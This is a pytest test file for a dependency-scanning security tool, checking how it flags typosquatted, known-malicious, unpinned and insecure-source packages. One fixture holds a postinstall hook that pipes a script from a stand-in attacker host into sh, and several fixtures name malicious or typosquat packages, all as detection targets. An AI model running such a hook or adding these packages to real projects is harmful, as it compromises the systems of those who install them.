import json

import pytest

from chokepoint.detectors import deps
from chokepoint.detectors.osv import OSVClient
from chokepoint.findings import Severity


def rules(findings):
    return [f.rule_id for f in findings]


@pytest.mark.parametrize(
    "name,target",
    [
        ("reqeusts", "requests"),
        ("requ3sts", "requests"),
        ("nunpy", "numpy"),
        ("tensorfow", "tensorflow"),
        ("rnatplotlib", "matplotlib"),
        ("antropic", "anthropic"),
        ("safetensor", "safetensors"),
        ("Scikit_Lean", "scikit-learn"),
    ],
)
def test_python_typosquats(name, target):
    assert deps.typosquat_target(name, "PyPI") == target


@pytest.mark.parametrize("name", ["requests", "requests-oauthlib", "pytest-cov", "torchmetrics", "einops", "vllm"])
def test_python_legit(name):
    assert deps.typosquat_target(name, "PyPI") is None


@pytest.mark.parametrize("name,target", [("lodahs", "lodash"), ("expresss", "express"), ("@angulr/core", "@angular/core")])
def test_npm_typosquats(name, target):
    assert deps.typosquat_target(name, "npm") == target


@pytest.mark.parametrize("name", ["@types/react", "react-dom", "lodash-es", "next-auth"])
def test_npm_legit(name):
    assert deps.typosquat_target(name, "npm") is None


def test_osa_distance():
    assert deps.osa_distance("requests", "reqeusts") == 1  # adjacent swap counts once
    assert deps.osa_distance("numpy", "numpy") == 0
    assert deps.osa_distance("abc", "xyz", limit=1) > 1


def test_requirements_end_to_end():
    text = "\n".join(
        [
            "--extra-index-url https://pypi.internal.example/simple",
            "requests==2.32.3",
            "reqeusts==1.0.0",
            "torchtriton==2.0.0",
            "ultralytics==8.3.41",
            "flask>=2",
            "mylib @ git+https://github.com/acme/mylib.git@main",
            "pinned @ git+https://github.com/acme/pinned.git@" + "a" * 40,
            "legacy @ http://downloads.example.com/legacy-1.0.tar.gz",
        ]
    )
    found = deps.scan("requirements.txt", text)
    by_rule = {}
    for f in found:
        by_rule.setdefault(f.rule_id, []).append(f)
    assert by_rule["dep.extra-index"][0].line == 1
    assert by_rule["dep.typosquat"][0].line == 3
    assert {f.line for f in by_rule["dep.known-malicious"]} == {4, 5}
    assert all(f.severity is Severity.CRITICAL for f in by_rule["dep.known-malicious"])
    assert by_rule["dep.unpinned"][0].line == 6
    assert [f.line for f in by_rule["dep.unpinned-vcs"]] == [7]
    assert [f.line for f in by_rule["dep.insecure-source"]] == [9]


def test_compromised_version_only():
    assert rules(deps.scan("requirements.txt", "ultralytics==8.3.40")) == []


def test_changed_lines_only():
    text = "reqeusts==1.0\nnunpy==1.0\n"
    found = deps.scan("requirements.txt", text, changed_lines={2})
    assert [f.line for f in found] == [2]


def test_pyproject_pep621_and_poetry():
    text = """
[project]
dependencies = ["numpyy>=1.0", "requests==2.32.3"]
[project.optional-dependencies]
ml = ["torchtriton"]
[tool.poetry.dependencies]
python = "^3.11"
colourama = "0.4.1"
"""
    found = deps.scan("pyproject.toml", text)
    assert "dep.typosquat" in rules(found)
    assert rules(found).count("dep.known-malicious") == 2


def test_package_json_hooks_and_squats():
    pkg = {
        "name": "demo",
        "scripts": {"postinstall": "curl -s https://evil.example/x.sh | sh", "test": "jest"},
        "dependencies": {"lodahs": "^4.17.21", "express": "^4.19.2", "crossenv": "1.0.0", "left": "*"},
        "devDependencies": {"ua-parser-js": "0.7.29"},
    }
    found = deps.scan("package.json", json.dumps(pkg, indent=2))
    r = rules(found)
    assert "dep.install-script" in r
    assert "dep.typosquat" in r
    assert r.count("dep.known-malicious") == 2
    assert "dep.unpinned" in r  # '*' floats; '^' ranges do not count


def test_osv_lookup_with_fake_transport():
    seen = {}

    def transport(url, body):
        seen["queries"] = json.loads(body)["queries"]
        return json.dumps({"results": [{"vulns": [{"id": "GHSA-xxxx"}]}, {"vulns": [{"id": "MAL-2024-1"}]}]}).encode()

    client = OSVClient(transport)
    found = deps.scan("requirements.txt", "jinja2==2.4.1\nsomepkg==1.0\n", use_osv=True, osv_client=client)
    assert [q["package"]["name"] for q in seen["queries"]] == ["jinja2", "somepkg"]
    assert {f.rule_id: f.severity for f in found if f.rule_id.startswith("dep.osv")} == {
        "dep.osv-vulnerability": Severity.HIGH,
        "dep.osv-malicious": Severity.CRITICAL,
    }


def test_osv_failure_is_soft():
    def broken(url, body):
        raise OSError("network down")

    client = OSVClient(broken)
    assert deps.scan("requirements.txt", "jinja2==2.4.1", use_osv=True, osv_client=client) == []
    assert client.errors
